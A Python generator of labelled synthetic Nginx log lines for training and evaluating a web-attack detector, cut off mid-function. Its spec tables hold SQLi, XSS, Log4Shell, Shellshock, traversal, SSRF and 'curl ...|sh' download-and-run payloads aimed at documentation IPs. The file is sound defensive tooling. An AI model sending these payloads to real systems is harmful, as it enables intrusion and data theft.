"""Synthetic attack payload, adversarial-padding, and multi-line IP session generator.

Design invariants:
- Attack families are strictly partitioned between `split="train"` and `split="test"`
  so no variant of a held-out family leaks into training.
- Multi-line IP sessions (auth brute-force, mixed benign+attack, benign asset bursts,
  benign RSS sync with isolated 401s) are rendered as real chronological Nginx lines
  and passed through the exact production `parse_access_line` + `RollingWindowTracker`.
- All generated hosts/IPs strictly use RFC 5737 documentation IPs and RFC 2606 domains
  (or the caller's gitignored SiteProfile routes at runtime).
"""

from __future__ import annotations

import io
import random
from dataclasses import dataclass
from datetime import UTC, datetime

from log_ai.features import RollingWindowTracker, WindowFeatures
from log_ai.parser import MAX_LINE_BYTES, ParsedAccessRecord, iter_bounded_lines, parse_access_line
from log_ai.site_profile import SiteProfile

_RFC5737_PREFIXES = ("192.0.2.", "198.51.100.", "203.0.113.")

_BENIGN_UAS = (
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/145.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:140.0) Gecko/20100101 Firefox/140.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/144.0.0.0 Safari/537.36",
    "NetNewsWire (RSS Reader; https://netnewswire.com/)",
    "okhttp/4.12.0",
)

_ATTACKER_UAS = (
    "curl/8.7.1",
    "python-requests/2.32.0",
    "Go-http-client/1.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "-",
)


@dataclass(frozen=True)
class SyntheticExample:
    record: ParsedAccessRecord
    window: WindowFeatures
    label: str
    family: str
    subsuite: str  # "request" | "adversarial_padding" | "session"
    session_id: str | None = None
    session_label: str | None = None


@dataclass(frozen=True)
class _PayloadSpec:
    label: str
    family: str
    method: str
    target_templates: tuple[str, ...]
    ua_templates: tuple[str, ...]
    statuses: tuple[int, ...]
    raw_request_override: str | None = None


TRAIN_REQUEST_SPECS: tuple[_PayloadSpec, ...] = (
    # injection_sqli_xss (train families)
    _PayloadSpec(
        "injection_sqli_xss",
        "syn:sqli_union_select",
        "GET",
        (
            "/?id=1'+UNION+SELECT+1,2,3--",
            "/blog/?q=test'+UNION+ALL+SELECT+username,password+FROM+users--",
            "/tags/?tag=1%20union%20select%20null,version()--",
        ),
        _ATTACKER_UAS,
        (200, 400, 404),
    ),
    _PayloadSpec(
        "injection_sqli_xss",
        "syn:sqli_boolean_or",
        "GET",
        (
            "/?id=1'+OR+'1'='1",
            "/login?user=admin'+OR+1=1--",
            "/blog/?p=1%27%20or%201=1%20--",
        ),
        _ATTACKER_UAS,
        (200, 400, 404),
    ),
    _PayloadSpec(
        "injection_sqli_xss",
        "syn:sqli_sleep_blind",
        "GET",
        (
            "/?id=1'+AND+SLEEP(5)--",
            "/search?q=1)+AND+BENCHMARK(5000000,MD5(1))--",
        ),
        _ATTACKER_UAS,
        (200, 404),
    ),
    _PayloadSpec(
        "injection_sqli_xss",
        "syn:xss_script_tag",
        "GET",
        (
            "/?q=<script>alert(1)</script>",
            "/blog/?s=%3Cscript%3Edocument.cookie%3C/script%3E",
            "/search?term='><script>confirm('x')</script>",
        ),
        _ATTACKER_UAS,
        (200, 404),
    ),
    _PayloadSpec(
        "injection_sqli_xss",
        "syn:xss_img_onerror",
        "GET",
        (
            "/?name=<img+src=x+onerror=alert(1)>",
            "/blog/?q=%22%3E%3Cimg%20src=x%20onerror=prompt(1)%3E",
        ),
        _ATTACKER_UAS,
        (200, 404),
    ),
    _PayloadSpec(
        "injection_sqli_xss",
        "syn:ssti_jinja",
        "GET",
        (
            "/?name={{7*7}}",
            "/search?q={{config.__class__.__mro__}}",
        ),
        _ATTACKER_UAS,
        (200, 404),
    ),
    _PayloadSpec(
        "injection_sqli_xss",
        "syn:jndi_ldap_ua",
        "GET",
        ("/", "/blog/", "/about/"),
        (
            "${jndi:ldap://198.51.100.99:1389/Exploit}",
            "Mozilla/5.0 ${jndi:dns://198.51.100.99/a}",
        ),
        (200, 404),
    ),
    # path_traversal_rce (train families)
    _PayloadSpec(
        "path_traversal_rce",
        "syn:rce_dotdot_passwd",
        "GET",
        (
            "/../../../../etc/passwd",
            "/static/../../../etc/shadow",
            "/blog/..%2f..%2f..%2fetc/passwd",
        ),
        _ATTACKER_UAS,
        (400, 404),
    ),
    _PayloadSpec(
        "path_traversal_rce",
        "syn:rce_cgi_encoded",
        "GET",
        (
            "/cgi-bin/.%2e/.%2e/.%2e/bin/sh",
            "/cgi-bin/%2e%2e/%2e%2e/etc/passwd",
        ),
        _ATTACKER_UAS,
        (400, 404),
    ),
    _PayloadSpec(
        "path_traversal_rce",
        "syn:rce_shellshock_ua",
        "GET",
        ("/cgi-bin/status", "/cgi-bin/test.cgi", "/"),
        (
            "() { :; }; echo; /bin/bash -c 'id'",
            "() { ignored;};/bin/sh -c 'wget http://203.0.113.5/x'",
        ),
        (200, 404),
    ),
    _PayloadSpec(
        "path_traversal_rce",
        "syn:rce_phpunit_eval",
        "POST",
        (
            "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
            "/phpunit/eval-stdin.php",
        ),
        _ATTACKER_UAS,
        (404, 405),
    ),
    _PayloadSpec(
        "path_traversal_rce",
        "syn:rce_cmd_wget",
        "GET",
        (
            "/cgi-bin/cmd.cgi?cmd=wget+http://203.0.113.8/bot+-O+/tmp/b",
            "/shell.php?cmd=curl+http://203.0.113.8/s|sh",
        ),
        _ATTACKER_UAS,
        (404,),
    ),
    # open_proxy_ssrf (train families)
    _PayloadSpec(
        "open_proxy_ssrf",
        "syn:proxy_connect_https",
        "CONNECT",
        ("external.invalid:443", "mail.invalid:25"),
        _ATTACKER_UAS,
        (400,),
    ),
    _PayloadSpec(
        "open_proxy_ssrf",
        "syn:proxy_abs_http",
        "GET",
        ("http://proxycheck.invalid/", "http://other.invalid/ip"),
        _ATTACKER_UAS,
        (200, 400, 404),
    ),
    _PayloadSpec(
        "open_proxy_ssrf",
        "syn:ssrf_aws_imds",
        "GET",
        (
            "/?url=http://169.254.169.254/latest/meta-data/iam/",
            "/fetch?target=http://169.254.169.254/latest/user-data",
        ),
        _ATTACKER_UAS,
        (200, 404),
    ),
    # secret_cms_probe (train families)
    _PayloadSpec(
        "secret_cms_probe",
        "syn:probe_dotenv_variants",
        "GET",
        ("/.env", "/.env.production", "/api/.env", "/%2eenv"),
        _ATTACKER_UAS,
        (301, 404),
    ),
    _PayloadSpec(
        "secret_cms_probe",
        "syn:probe_git_objects",
        "GET",
        ("/.git/config", "/.git/HEAD", "/.svn/entries"),
        _ATTACKER_UAS,
        (301, 404),
    ),
    _PayloadSpec(
        "secret_cms_probe",
        "syn:probe_wp_core",
        "GET",
        ("/wp-login.php", "/wp-admin/install.php", "/xmlrpc.php"),
        _ATTACKER_UAS,
        (301, 404),
    ),
    # protocol_abuse (train families)
    _PayloadSpec(
        "protocol_abuse",
        "syn:proto_rdp_cookie",
        "GET",
        ("/",),
        ("-",),
        (400,),
        raw_request_override=r"\x03\x00\x00/*\xE0\x00\x00\x00\x00\x00Cookie: mstshash=admin",
    ),
    _PayloadSpec(
        "protocol_abuse",
        "syn:proto_tls_on_http",
        "GET",
        ("/",),
        ("-",),
        (400,),
        raw_request_override=r"\x16\x03\x01\x00{\x01\x00\x00w\x03\x03\xBB\x87F\x1A",
    ),
    _PayloadSpec(
        "protocol_abuse",
        "syn:proto_ssh_banner",
        "GET",
        ("/",),
        ("-",),
        (400,),
        raw_request_override="SSH-2.0-OpenSSH_9.6",
    ),
    # recon_scanner (train families)
    _PayloadSpec(
        "recon_scanner",
        "syn:recon_scanner_ua",
        "GET",
        ("/", "/robots.txt", "/favicon.ico"),
        (
            "Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)",
            "Mozilla/5.0 zgrab/0.x",
            "Mozilla/5.0 (compatible; Infrawatch/1.0)",
        ),
        (200, 400, 404),
    ),
    _PayloadSpec(
        "recon_scanner",
        "syn:recon_405_root",
        "POST",
        ("/", "/about/"),
        _ATTACKER_UAS,
        (405,),
    ),
)

# Strictly disjoint attack families for the held-out Synthetic & Unseen-Family Robustness Suite
TEST_REQUEST_SPECS: tuple[_PayloadSpec, ...] = (
    # injection_sqli_xss (held-out test families)
    _PayloadSpec(
        "injection_sqli_xss",
        "syn:sqli_extractvalue_xml",
        "GET",
        (
            "/?item=1'+AND+EXTRACTVALUE(1,CONCAT(0x7e,(SELECT+database())))--",
            "/blog/?id=1+AND+UPDATEXML(1,CONCAT(0x7e,version()),1)--",
        ),
        _ATTACKER_UAS,
        (200, 404),
    ),
    _PayloadSpec(
        "injection_sqli_xss",
        "syn:sqli_waitfor_mssql",
        "GET",
        (
            "/?id=1;WAITFOR+DELAY+'0:0:5'--",
            "/tags/?t=1';WAITFOR%20DELAY%20'0:0:5'--",
        ),
        _ATTACKER_UAS,
        (200, 404),
    ),
    _PayloadSpec(
        "injection_sqli_xss",
        "syn:sqli_pg_sleep",
        "GET",
        (
            "/?id=1;SELECT+pg_sleep(5)--",
            "/blog/?q=1'+OR+(SELECT+1+FROM+pg_sleep(5))--",
        ),
        _ATTACKER_UAS,
        (200, 404),
    ),
    _PayloadSpec(
        "injection_sqli_xss",
        "syn:xss_svg_onload",
        "GET",
        (
            "/?q=%27%3E%3Csvg%2Fonload=confirm(1)%3E",
            "/search?s=<svg/onload=alert(document.domain)>",
        ),
        _ATTACKER_UAS,
        (200, 404),
    ),
    _PayloadSpec(
        "injection_sqli_xss",
        "syn:xss_js_href",
        "GET",
        (
            "/?next=javascript:alert(1)",
            "/blog/?ref=javascript:confirm(document.cookie)",
        ),
        _ATTACKER_UAS,
        (200, 404),
    ),
    _PayloadSpec(
        "injection_sqli_xss",
        "syn:ssti_freemarker",
        "GET",
        (
            "/?tpl=${7*7}",
            "/search?q=#{7*7}&fmt=freemarker.template.utility.Execute",
        ),
        _ATTACKER_UAS,
        (200, 404),
    ),
    _PayloadSpec(
        "injection_sqli_xss",
        "syn:jndi_rmi_obfuscated_ua",
        "GET",
        ("/", "/tags/"),
        (
            "${jndi:rmi://203.0.113.44:1099/obj}",
            "Mozilla/5.0 ${${lower:j}ndi:ldap://203.0.113.44/a}",
        ),
        (200, 404),
    ),
    # path_traversal_rce (held-out test families)
    _PayloadSpec(
        "path_traversal_rce",
        "syn:rce_double_encoded_traversal",
        "GET",
        (
            "/%252e%252e/%252e%252e/%252e%252e/etc/passwd",
            "/assets/%252e%252e/%252e%252e/win.ini",
        ),
        _ATTACKER_UAS,
        (400, 404),
    ),
    _PayloadSpec(
        "path_traversal_rce",
        "syn:rce_proc_self_environ",
        "GET",
        (
            "/download?file=../../../../proc/self/environ",
            "/index?page=../../../proc/self/cmdline",
        ),
        _ATTACKER_UAS,
        (200, 404),
    ),
    _PayloadSpec(
        "path_traversal_rce",
        "syn:rce_thinkphp_invoke",
        "GET",
        (
            "/index.php?s=/index/\\think\\app/invokefunction&function=call_user_func_array",
            "/?s=index/think/app/invokefunction",
        ),
        _ATTACKER_UAS,
        (200, 404),
    ),
    _PayloadSpec(
        "path_traversal_rce",
        "syn:rce_nas_cmd_base64",
        "GET",
        (
            "/cgi-bin/nas_sharing.cgi?user=messagebus&cmd=15&system=echo+ok|sh",
            "/cgi-bin/nas_sharing.cgi?user=root&cmd=system&system=chmod+777+/tmp/x",
        ),
        _ATTACKER_UAS,
        (404,),
    ),
    _PayloadSpec(
        "path_traversal_rce",
        "syn:rce_webshell_param",
        "POST",
        ("/ALFA_DATA/alfacgiapi/perl.alfa", "/c99.php?cmd=id"),
        _ATTACKER_UAS,
        (301, 404),
    ),
    # open_proxy_ssrf (held-out test families)
    _PayloadSpec(
        "open_proxy_ssrf",
        "syn:ssrf_gcp_metadata",
        "GET",
        (
            "/?url=http://metadata.google.internal/computeMetadata/v1/",
            "/proxy?dest=http://169.254.170.2/v2/credentials",
        ),
        _ATTACKER_UAS,
        (200, 404),
    ),
    _PayloadSpec(
        "open_proxy_ssrf",
        "syn:ssrf_gopher_scheme",
        "GET",
        (
            "/?url=gopher://127.0.0.1:6379/_INFO",
            "/fetch?src=dict://127.0.0.1:11211/stat",
        ),
        _ATTACKER_UAS,
        (200, 404),
    ),
    _PayloadSpec(
        "open_proxy_ssrf",
        "syn:ssrf_file_scheme",
        "GET",
        ("/?url=file:///etc/hostname", "/preview?uri=file:///etc/hosts"),
        _ATTACKER_UAS,
        (200, 404),
    ),
    # secret_cms_probe (held-out test families)
    _PayloadSpec(
        "secret_cms_probe",
        "syn:probe_actuator_heapdump",
        "GET",
        ("/actuator/env", "/actuator/heapdump", "/solr/admin/info/system"),
        _ATTACKER_UAS,
        (301, 404),
    ),
    _PayloadSpec(
        "secret_cms_probe",
        "syn:probe_docker_compose",
        "GET",
        ("/docker-compose.yml", "/composer.json", "/appsettings.json"),
        _ATTACKER_UAS,
        (301, 404),
    ),
    _PayloadSpec(
        "secret_cms_probe",
        "syn:probe_laravel_telescope",
        "GET",
        ("/telescope/requests", "/server-status", "/phpmyadmin/index.php"),
        _ATTACKER_UAS,
        (301, 404),
    ),
    # protocol_abuse (held-out test families)
    _PayloadSpec(
        "protocol_abuse",
        "syn:proto_gh0st_binary",
        "GET",
        ("/",),
        ("-",),
        (400,),
        raw_request_override=r"Gh0st\xAD\x00\x00\x00\xE0\x00\x00\x00x\x9CKS",
    ),
    _PayloadSpec(
        "protocol_abuse",
        "syn:proto_http2_preface",
        "PRI",
        ("*",),
        ("-",),
        (400,),
        raw_request_override="PRI * HTTP/2.0",
    ),
    # recon_scanner (held-out test families)
    _PayloadSpec(
        "recon_scanner",
        "syn:recon_nuclei_sweep",
        "GET",
        ("/webui/", "/geoserver/web/", "/boaform/admin/formLogin"),
        ("Nuclei - Open-source project", "Nikto/2.5.0", "ffuf/2.1.0"),
        (404,),
    ),
    _PayloadSpec(
        "recon_scanner",
        "syn:recon_413_probe",
        "POST",
        ("/",),
        _ATTACKER_UAS,
        (413,),
    ),
)


def get_family_sets() -> tuple[frozenset[str], frozenset[str]]:
    """Return (train_families, test_families) to verify strict zero-overlap partitioning."""
    train_req = {spec.family for spec in TRAIN_REQUEST_SPECS}
    test_req = {spec.family for spec in TEST_REQUEST_SPECS}
    train_sess = {
        "syn_sess:auth_fast_credential_stuffing",
        "syn_sess:auth_webdav_spray",
        "syn_sess:recon_dir_burst",
        "syn_sess:benign_page_asset_burst_train",
        "syn_sess:benign_rss_sync_train",
        "syn_sess:benign_webdav_sync_train",
    }
    test_sess = {
        "syn_sess:auth_slow_retry_backoff",
        "syn_sess:auth_mixed_benign_then_burst",
        "syn_sess:auth_burst_then_200_compromise",
        "syn_sess:recon_mixed_nat_burst",
        "syn_sess:benign_page_asset_burst_test",
        "syn_sess:benign_rss_sync_test",
        "syn_sess:benign_webdav_sync_test",
    }
    train_pad = {
        "syn_pad_train:path_sqli_boolean",
        "syn_pad_train:query_xss_img",
        "syn_pad_train:path_jndi_dns_ua",
        "syn_pad_train:ua_rce_traversal",
        "syn_pad_train:middle_sqli_sleep",
        "syn_pad_train:benign_long_url",
    }
    pad_test = {
        "pad:path_prefix_sqli_query",
        "pad:query_prefix_xss_tail",
        "pad:path_prefix_jndi_ua",
        "pad:ua_prefix_shellshock_tail",
        "pad:middle_padded_sqli",
        "pad:oversized_16kib_line",
    }
    return frozenset(train_req | train_sess | train_pad), frozenset(
        test_req | test_sess | pad_test
    )


def _format_nginx_ts(epoch: float) -> str:
    dt = datetime.fromtimestamp(epoch, tz=UTC)
    return dt.strftime("%d/%b/%Y:%H:%M:%S +0000")


def _random_doc_ip(rng: random.Random) -> str:
    prefix = rng.choice(_RFC5737_PREFIXES)
    return f"{prefix}{rng.randint(1, 254)}"


def _render_access_line(
    *,
    ip: str,
    epoch: float,
    method: str,
    target: str,
    status: int,
    bytes_sent: int,
    referrer: str,
    ua: str,
    raw_request_override: str | None = None,
) -> bytes:
    req = raw_request_override if raw_request_override is not None else f"{method} {target} HTTP/1.1"
    ts = _format_nginx_ts(epoch)
    return f'{ip} - - [{ts}] "{req}" {status} {bytes_sent} "{referrer}" "{ua}"\n'.encode()


def generate_synthetic_requests(
    *,
    split: str,
    per_spec: int = 12,
    seed: int = 42,
    profile: SiteProfile | None = None,
    base_epoch: float = 1_796_000_000.0,
) -> list[SyntheticExample]:
    """Generate single-request synthetic payloads strictly partitioned by attack family."""
    if split not in ("train", "test"):
        raise ValueError(f"split must be 'train' or 'test', got {split!r}")

    site = profile or SiteProfile()
    specs = TRAIN_REQUEST_SPECS if split == "train" else TEST_REQUEST_SPECS
    rng = random.Random(seed)
    tracker = RollingWindowTracker(window_seconds=60.0, profile=site)
    examples: list[SyntheticExample] = []
    cur_epoch = base_epoch

    for spec in specs:
        for _ in range(per_spec):
            cur_epoch += rng.uniform(5.0, 45.0)
            ip = _random_doc_ip(rng)
            target = rng.choice(spec.target_templates)
            ua = rng.choice(spec.ua_templates)
            status = rng.choice(spec.statuses)
            bytes_sent = rng.randint(150, 24000) if status == 200 else rng.randint(120, 600)
            raw = _render_access_line(
                ip=ip,
                epoch=cur_epoch,
                method=spec.method,
                target=target,
                status=status,
                bytes_sent=bytes_sent,
                referrer="-",
                ua=ua,
                raw_request_override=spec.raw_request_override,
            )
            rec = parse_access_line(raw.rstrip(b"\n"), profile=site)
            win = tracker.observe(rec)
            examples.append(
                SyntheticExample(
                    record=rec,
                    window=win,
                    label=spec.label,
                    family=spec.family,
                    subsuite="request",
                )
            )
    return examples


_BENIGN_PAD_WORDS = (
    "archive",
    "article",
    "notes",
    "photos",
    "guide",
    "feed",
    "reader",
    "entry",
    "section",
    "topic",
    "summary",
    "changelog",
    "release",
    "docs",
    "category",
    "journal",
    "gallery",
    "reference",
    "index",
    "overview",
)


def _make_varied_benign_slug(rng: random.Random, target_chars: int = 960) -> str:
    """Build a varied, realistic benign URL slug exceeding per-field truncation budgets."""
    parts: list[str] = []
    length = 0
    step = 0
    while length < target_chars:
        word = rng.choice(_BENIGN_PAD_WORDS)
        seg = f"{word}-{rng.randint(10, 999)}"
        sep = "/" if (step % 4 == 3) else "-"
        parts.append(seg + sep)
        length += len(seg) + 1
        step += 1
    return "".join(parts).rstrip("-/")


def generate_train_padded_examples(
    *,
    repeats: int = 20,
    seed: int = 777,
    profile: SiteProfile | None = None,
    base_epoch: float = 1_796_100_000.0,
) -> list[SyntheticExample]:
    """Generate train-only padded examples (including benign long-URL negatives).

    Strictly uses train-only families (`syn_pad_train:*`), completely disjoint from
    the held-out `pad:*` adversarial padding test suite.
    """
    site = profile or SiteProfile()
    rss_root = site.rss_prefixes[0].rstrip("/") if site.rss_prefixes else "/rss"
    rng = random.Random(seed)
    examples: list[SyntheticExample] = []
    cur_epoch = base_epoch

    for idx in range(repeats):
        cur_epoch += 25.0
        ip = _random_doc_ip(rng)
        pad_tok = _make_varied_benign_slug(rng, target_chars=960)

        # 1. Padded path + boolean SQLi query (train-only family)
        t1 = f"/blog/{pad_tok}?p={idx}'+OR+'1'='1"
        r1 = parse_access_line(
            _render_access_line(
                ip=ip, epoch=cur_epoch, method="GET", target=t1, status=200,
                bytes_sent=12000, referrer="-", ua="Mozilla/5.0",
            ).rstrip(b"\n"),
            profile=site,
        )
        examples.append(
            SyntheticExample(
                r1, WindowFeatures(1, 0.0, 0, 1), "injection_sqli_xss",
                "syn_pad_train:path_sqli_boolean", "request",
            )
        )

        # 2. Padded query + img onerror XSS tail (train-only family)
        cur_epoch += 5.0
        t2 = f"/blog/?ref={pad_tok}&name=<img+src=x+onerror=alert({idx})>"
        r2 = parse_access_line(
            _render_access_line(
                ip=ip, epoch=cur_epoch, method="GET", target=t2, status=200,
                bytes_sent=9000, referrer="-", ua="Mozilla/5.0",
            ).rstrip(b"\n"),
            profile=site,
        )
        examples.append(
            SyntheticExample(
                r2, WindowFeatures(1, 0.0, 0, 1), "injection_sqli_xss",
                "syn_pad_train:query_xss_img", "request",
            )
        )

        # 3. Padded path + JNDI DNS in User-Agent (train-only family)
        cur_epoch += 5.0
        t3 = f"/about/{pad_tok}"
        ua3 = f"Mozilla/5.0 ${{jndi:dns://198.51.100.88/t{idx}}}"
        r3 = parse_access_line(
            _render_access_line(
                ip=ip, epoch=cur_epoch, method="GET", target=t3, status=200,
                bytes_sent=8000, referrer="-", ua=ua3,
            ).rstrip(b"\n"),
            profile=site,
        )
        examples.append(
            SyntheticExample(
                r3, WindowFeatures(1, 0.0, 0, 1), "injection_sqli_xss",
                "syn_pad_train:path_jndi_dns_ua", "request",
            )
        )

        # 4. Padded UA + path traversal RCE (train-only family)
        cur_epoch += 5.0
        ua4 = f"Mozilla/5.0 ({pad_tok[:500]}) curl/8.7.1"
        t4 = f"/static/{pad_tok[:500]}/../../../../etc/passwd"
        r4 = parse_access_line(
            _render_access_line(
                ip=ip, epoch=cur_epoch, method="GET", target=t4, status=400,
                bytes_sent=150, referrer="-", ua=ua4,
            ).rstrip(b"\n"),
            profile=site,
        )
        examples.append(
            SyntheticExample(
                r4, WindowFeatures(1, 1.0, 0, 1), "path_traversal_rce",
                "syn_pad_train:ua_rce_traversal", "request",
            )
        )

        # 5. Middle-padded SLEEP SQLi (teaches mid_sig=1 signal)
        cur_epoch += 5.0
        t5 = f"/?a={pad_tok[:450]}&k=1'+AND+SLEEP(5)--&b={pad_tok[:450]}"
        r5 = parse_access_line(
            _render_access_line(
                ip=ip, epoch=cur_epoch, method="GET", target=t5, status=200,
                bytes_sent=11000, referrer="-", ua="Mozilla/5.0",
            ).rstrip(b"\n"),
            profile=site,
        )
        examples.append(
            SyntheticExample(
                r5, WindowFeatures(1, 0.0, 0, 1), "injection_sqli_xss",
                "syn_pad_train:middle_sqli_sleep", "request",
            )
        )

        # 6-10. Balanced hard-negative BENIGN long URLs, RSS/static pages & long UAs (trunc=1, mid_sig=0 -> benign!)
        benign_variants = (
            (
                f"{rss_root}/reader/api/0/stream/items/ids?n=1000&output=json&c={pad_tok[:500]}&page={idx}",
                f"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7; {pad_tok[:300]}) Chrome/145.0.0.0",
            ),
            (
                f"/blog/{pad_tok[:450]}/?utm_source=feed&page={idx}",
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:140.0) Gecko/20100101 Firefox/140.0",
            ),
            (
                f"/index.xml?cache={pad_tok[:420]}",
                "Mozilla/5.0 (compatible; FeedReader/2.3; +https://example.com/reader)",
            ),
            (
                f"/tags/{pad_tok[:420]}/",
                f"Mozilla/5.0 (X11; Linux x86_64; {pad_tok[:320]}) AppleWebKit/537.36 Chrome/144.0.0.0",
            ),
            (
                f"/photos/{pad_tok[:400]}.jpg",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/145.0.0.0",
            ),
        )
        for b_target, b_ua in benign_variants:
            cur_epoch += 3.0
            r_b = parse_access_line(
                _render_access_line(
                    ip=ip, epoch=cur_epoch, method="GET", target=b_target, status=200,
                    bytes_sent=18000, referrer="-", ua=b_ua,
                ).rstrip(b"\n"),
                profile=site,
            )
            examples.append(
                SyntheticExample(
                    r_b, WindowFeatures(1, 0.0, 0, 1), "benign",
                    "syn_pad_train:benign_long_url", "request",
                )
            )

    return examples


def generate_adversarial_padding_examples(
    *,
    repeats: int = 4,
    seed: int = 1337,
    profile: SiteProfile | None = None,
    base_epoch: float = 1_796_200_000.0,
) -> list[SyntheticExample]:
    """Generate adversarial padded malicious requests beyond every field/line truncation boundary."""
    site = profile or SiteProfile()
    rng = random.Random(seed)
    examples: list[SyntheticExample] = []
    cur_epoch = base_epoch

    for idx in range(repeats):
        cur_epoch += 30.0
        ip = _random_doc_ip(rng)
        pad_char = chr(ord("a") + (idx % 26))

        # 1. Padded benign PATH (>1000 chars) + SQLi query suffix
        p1 = "/blog/" + (pad_char * 1100) + f"?id={idx}'+UNION+SELECT+1,password+FROM+users--"
        r1 = parse_access_line(
            _render_access_line(
                ip=ip, epoch=cur_epoch, method="GET", target=p1, status=200,
                bytes_sent=12000, referrer="-", ua="Mozilla/5.0",
            ).rstrip(b"\n"),
            profile=site,
        )
        examples.append(
            SyntheticExample(
                r1, WindowFeatures(1, 0.0, 0, 1), "injection_sqli_xss",
                "pad:path_prefix_sqli_query", "adversarial_padding",
            )
        )

        # 2. Padded benign QUERY (>1000 chars) + XSS tail
        cur_epoch += 10.0
        p2 = f"/search?utm_pad={pad_char * 1100}&q=%27%3E%3Csvg%2Fonload=confirm({idx})%3E"
        r2 = parse_access_line(
            _render_access_line(
                ip=ip, epoch=cur_epoch, method="GET", target=p2, status=200,
                bytes_sent=8000, referrer="-", ua="Mozilla/5.0",
            ).rstrip(b"\n"),
            profile=site,
        )
        examples.append(
            SyntheticExample(
                r2, WindowFeatures(1, 0.0, 0, 1), "injection_sqli_xss",
                "pad:query_prefix_xss_tail", "adversarial_padding",
            )
        )

        # 3. Padded benign PATH (>1000 chars) + Log4Shell in User-Agent
        cur_epoch += 10.0
        p3 = "/tags/" + (pad_char * 1100)
        ua3 = f"Mozilla/5.0 ${{jndi:ldap://203.0.113.77:1389/x{idx}}}"
        r3 = parse_access_line(
            _render_access_line(
                ip=ip, epoch=cur_epoch, method="GET", target=p3, status=200,
                bytes_sent=9500, referrer="-", ua=ua3,
            ).rstrip(b"\n"),
            profile=site,
        )
        examples.append(
            SyntheticExample(
                r3, WindowFeatures(1, 0.0, 0, 1), "injection_sqli_xss",
                "pad:path_prefix_jndi_ua", "adversarial_padding",
            )
        )

        # 4. Padded User-Agent (>700 chars) + Shellshock tail
        cur_epoch += 10.0
        ua4 = f"Mozilla/5.0 ({pad_char * 750}) () {{ :; }}; /bin/sh -c 'id {idx}'"
        r4 = parse_access_line(
            _render_access_line(
                ip=ip, epoch=cur_epoch, method="GET", target="/", status=200,
                bytes_sent=15000, referrer="-", ua=ua4,
            ).rstrip(b"\n"),
            profile=site,
        )
        examples.append(
            SyntheticExample(
                r4, WindowFeatures(1, 0.0, 0, 1), "path_traversal_rce",
                "pad:ua_prefix_shellshock_tail", "adversarial_padding",
            )
        )

        # 5. Middle-padded SQLi payload (benign head + SQLi middle + benign tail)
        cur_epoch += 10.0
        p5 = f"/?head={pad_char * 500}&x=1'+UNION+SELECT+1,2,3--&tail={pad_char * 500}"
        r5 = parse_access_line(
            _render_access_line(
                ip=ip, epoch=cur_epoch, method="GET", target=p5, status=200,
                bytes_sent=11000, referrer="-", ua="Mozilla/5.0",
            ).rstrip(b"\n"),
            profile=site,
        )
        examples.append(
            SyntheticExample(
                r5, WindowFeatures(1, 0.0, 0, 1), "injection_sqli_xss",
                "pad:middle_padded_sqli", "adversarial_padding",
            )
        )

        # 6. Oversized >16 KiB raw log line routed through iter_bounded_lines
        cur_epoch += 10.0
        p6 = "/cgi-bin/.%2e/.%2e/bin/sh?pad=" + (pad_char * (MAX_LINE_BYTES + 2048))
        raw6 = _render_access_line(
            ip=ip, epoch=cur_epoch, method="GET", target=p6, status=400,
            bytes_sent=150, referrer="-", ua="curl/8.7.1",
        )
        bounded = next(iter_bounded_lines(io.BytesIO(raw6)))
        r6 = parse_access_line(
            bounded.raw,
            profile=site,
            line_truncated=bounded.line_truncated,
            original_line_bytes=bounded.original_byte_len,
        )
        examples.append(
            SyntheticExample(
                r6, WindowFeatures(1, 1.0, 0, 1), "path_traversal_rce",
                "pad:oversized_16kib_line", "adversarial_padding",
            )
        )

    return examples


def generate_synthetic_sessions(
    *,
    split: str,
    sessions_per_type: int = 8,
    seed: int = 99,
    profile: SiteProfile | None = None,
    base_epoch: float = 1_796_400_000.0,
) -> list[SyntheticExample]:
    """Generate coherent multi-line IP sessions passed through RollingWindowTracker."""
    if split not in ("train", "test"):
        raise ValueError(f"split must be 'train' or 'test', got {split!r}")

    site = profile or SiteProfile()
    rss_root = site.rss_prefixes[0].rstrip("/") if site.rss_prefixes else "/rss"
    dav_root = site.webdav_prefixes[0].rstrip("/") if site.webdav_prefixes else "/webdav"
    domain = site.site_domains[0] if site.site_domains else "example.com"

    rng = random.Random(seed)
    examples: list[SyntheticExample] = []
    cur_epoch = base_epoch
    sess_counter = 0

    def _run_session(
        session_label: str,
        family: str,
        events: list[tuple[float, str, str, int, int, str, str, str]],
    ) -> None:
        nonlocal sess_counter, cur_epoch
        sess_counter += 1
        sid = f"{split}_{family}_{sess_counter:03d}"
        ip = _random_doc_ip(rng)
        # Fresh per-session window tracker guarantees independent session evaluation
        tracker = RollingWindowTracker(window_seconds=60.0, profile=site)
        t = cur_epoch
        for dt_s, method, target, status, size, ref, ua, req_label in events:
            t += dt_s
            raw = _render_access_line(
                ip=ip, epoch=t, method=method, target=target,
                status=status, bytes_sent=size, referrer=ref, ua=ua,
            )
            rec = parse_access_line(raw.rstrip(b"\n"), profile=site)
            win = tracker.observe(rec)
            # For mixed sessions, only mark auth_bruteforce_abuse once window reflects burst
            effective_label = req_label
            if req_label == "auth_bruteforce_abuse" and win.auth_err < 5 and status != 200:
                # Early probes before burst threshold is reached remain labeled auth once >=3
                effective_label = "auth_bruteforce_abuse" if win.auth_err >= 3 else "benign"
            examples.append(
                SyntheticExample(
                    record=rec,
                    window=win,
                    label=effective_label,
                    family=family,
                    subsuite="session",
                    session_id=sid,
                    session_label=session_label,
                )
            )
        cur_epoch = t + 120.0

    for _ in range(sessions_per_type):
        ua_atk = rng.choice(_ATTACKER_UAS)
        ua_ok = rng.choice(_BENIGN_UAS)
        self_ref = f"https://{domain}/"

        if split == "train":
            # 1. Fast credential stuffing against RSS login
            n_attempts = rng.randint(10, 22)
            ev1 = [
                (
                    rng.uniform(0.3, 2.0),
                    "POST",
                    f"{rss_root}/accounts/ClientLogin",
                    401,
                    180,
                    "-",
                    ua_atk,
